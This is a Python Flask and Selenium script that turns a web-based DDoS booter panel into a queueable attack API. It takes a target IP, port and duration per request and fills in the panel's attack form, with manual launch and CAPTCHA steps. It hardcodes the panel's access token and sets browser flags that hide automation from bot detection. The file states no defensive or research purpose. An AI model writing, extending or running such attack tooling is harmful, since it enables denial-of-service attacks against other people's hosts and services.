from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from webdriver_manager.chrome import ChromeDriverManager
import time
import threading
import queue
import sys
import logging
import os

# ==================== CONFIGURATION ====================

WEBSITE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "d9728b64f7682d141405"

# ==================== END CONFIGURATION ====================

app = Flask(__name__)
task_queue = queue.Queue()
driver = None

def setup_browser():
    """Setup Chrome browser - NOT headless so you can see"""
    chrome_options = Options()
    # NOT headless - you will see the browser
    # chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1280,720")
    chrome_options.add_argument("--disable-blink-features=AutomationControlled")
    chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
    
    try:
        service = Service(ChromeDriverManager().install())
        driver = webdriver.Chrome(service=service, options=chrome_options)
        return driver
    except Exception as e:
        print(f"[-] Browser error: {e}")
        return None

def print_page_analysis():
    """Analyze and print all elements on page"""
    print("\n" + "="*60)
    print("PAGE ANALYSIS")
    print("="*60)
    
    # Print title
    print(f"Title: {driver.title}")
    print(f"URL: {driver.current_url}")
    
    # Find all input fields
    inputs = driver.find_elements(By.TAG_NAME, "input")
    print(f"\n📝 INPUT FIELDS ({len(inputs)}):")
    for i, inp in enumerate(inputs):
        inp_type = inp.get_attribute("type") or "text"
        inp_name = inp.get_attribute("name") or "no-name"
        inp_id = inp.get_attribute("id") or "no-id"
        inp_placeholder = inp.get_attribute("placeholder") or ""
        print(f"  [{i}] type={inp_type}, name={inp_name}, id={inp_id}, placeholder={inp_placeholder}")
    
    # Find all buttons
    buttons = driver.find_elements(By.TAG_NAME, "button")
    print(f"\n🔘 BUTTONS ({len(buttons)}):")
    for i, btn in enumerate(buttons):
        btn_text = btn.text or "no-text"
        btn_type = btn.get_attribute("type") or "no-type"
        print(f"  [{i}] text='{btn_text}', type={btn_type}")
    
    # Find all forms
    forms = driver.find_elements(By.TAG_NAME, "form")
    print(f"\n📋 FORMS ({len(forms)})")
    
    # Find all divs with class
    divs = driver.find_elements(By.CSS_SELECTOR, "div[class]")
    print(f"\n📦 DIVS WITH CLASS: {len(divs)}")
    for div in divs[:10]:  # Show first 10
        print(f"  class={div.get_attribute('class')}")
    
    # Check for any text containing "token" or "key"
    body_text = driver.find_element(By.TAG_NAME, "body").text.lower()
    if "token" in body_text:
        print("\n🔑 'token' found in page text")
    if "key" in body_text:
        print("🔑 'key' found in page text")
    
    print("="*60 + "\n")

def manual_login():
    """Let user manually login in the browser"""
    print("\n" + "="*60)
    print("⚠️ MANUAL LOGIN REQUIRED ⚠️")
    print("The browser window is now open.")
    print("Please MANUALLY login to the website:")
    print("1. Enter your access token")
    print("2. Solve any CAPTCHA")
    print("3. Click login")
    print("="*60)
    input("\nPress ENTER after you have successfully logged in...")
    
    # After login, wait for dashboard
    time.sleep(3)
    print(f"[+] Current URL: {driver.current_url}")
    return True

def init_session():
    """Initialize session with manual login"""
    global driver
    print("[*] Starting browser...")
    
    driver = setup_browser()
    if not driver:
        return False
    
    # Go to website
    print(f"[*] Loading {WEBSITE_URL}")
    driver.get(WEBSITE_URL)
    time.sleep(5)
    
    # Analyze page
    print_page_analysis()
    
    # Let user manually login
    if not manual_login():
        return False
    
    # Check if login was successful
    current_url = driver.current_url
    if "dashboard" in current_url or "panel" in current_url or "attack" in current_url:
        print("[+] Login successful!")
        return True
    else:
        print(f"[-] Login may have failed. Current URL: {current_url}")
        return False

def launch_attack(target_ip, target_port, duration):
    """Launch attack from the panel"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        # Go to attack page if not already there
        if "attack" not in driver.current_url:
            driver.get(f"{WEBSITE_URL}/attack-hub")
            time.sleep(5)
        
        print_page_analysis()
        
        # Try to find IP input
        ip_selectors = [
            "input[placeholder*='IP']",
            "input[placeholder*='ip']",
            "input[placeholder*='address']",
            "input[type='text']",
            "input[name='ip']",
            "input[id='ip']"
        ]
        
        ip_input = None
        for selector in ip_selectors:
            try:
                ip_input = driver.find_element(By.CSS_SELECTOR, selector)
                print(f"[+] Found IP input: {selector}")
                break
            except:
                continue
        
        if ip_input:
            ip_input.clear()
            ip_input.send_keys(target_ip)
            print(f"[+] IP set: {target_ip}")
        else:
            print("[-] Could not find IP input")
        
        time.sleep(1)
        
        # Try to find port input
        port_selectors = [
            "input[placeholder*='Port']",
            "input[placeholder*='port']",
            "input[type='number']",
            "input[name='port']",
            "input[id='port']"
        ]
        
        port_input = None
        for selector in port_selectors:
            try:
                port_input = driver.find_element(By.CSS_SELECTOR, selector)
                print(f"[+] Found Port input: {selector}")
                break
            except:
                continue
        
        if port_input:
            port_input.clear()
            port_input.send_keys(str(target_port))
            print(f"[+] Port set: {target_port}")
        
        time.sleep(1)
        
        # Try to find duration input
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            duration_inputs[1].clear()
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration set: {duration}s")
        
        time.sleep(1)
        
        # Try to find launch button
        launch_selectors = [
            "button:contains('Launch')",
            "button:contains('Attack')",
            "button:contains('Start')",
            "button[class*='accent']",
            "button[type='submit']",
            "input[type='submit']"
        ]
        
        # Manual click - ask user
        print("\n" + "="*60)
        print("⚠️ MANUAL ATTACK LAUNCH ⚠️")
        print("Please look at the browser window and:")
        print("1. Verify IP, Port, Duration are correct")
        print("2. Solve any CAPTCHA if present")
        print("3. Click the LAUNCH button manually")
        print("="*60)
        input("\nPress ENTER after you have launched the attack...")
        
        print(f"[✓] Attack launched manually!")
        return True
        
    except Exception as e:
        print(f"[-] Attack error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
            
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            success = launch_attack(target_ip, target_port, total_time)
            if success:
                print(f"[✓] Attack completed!")
            else:
                print(f"[-] Attack failed!")
            
        except Exception as e:
            print(f"[-] Worker error: {e}")
            
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    time_param = request.args.get('time')
    
    if not ip or not port or not time_param:
        return jsonify({"status": "error", "message": "Missing parameters. Use: ?ip=X&port=Y&time=Z"}), 400
    
    try:
        port = int(port)
        duration = int(time_param)
    except ValueError:
        return jsonify({"status": "error", "message": "Port and Time must be numbers"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added to queue",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API SERVER (MANUAL MODE)")
    print("="*60)
    print(f"Website: {WEBSITE_URL}")
    print("="*60)
    
    if not init_session():
        print("[-] Session initialization failed!")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 Test:")
    print("   curl 'http://localhost:5001/api?ip=1.1.1.1&port=80&time=60'")
    print("\n⚠️  MANUAL MODE: You will need to manually launch attacks in the browser")
    print("="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False)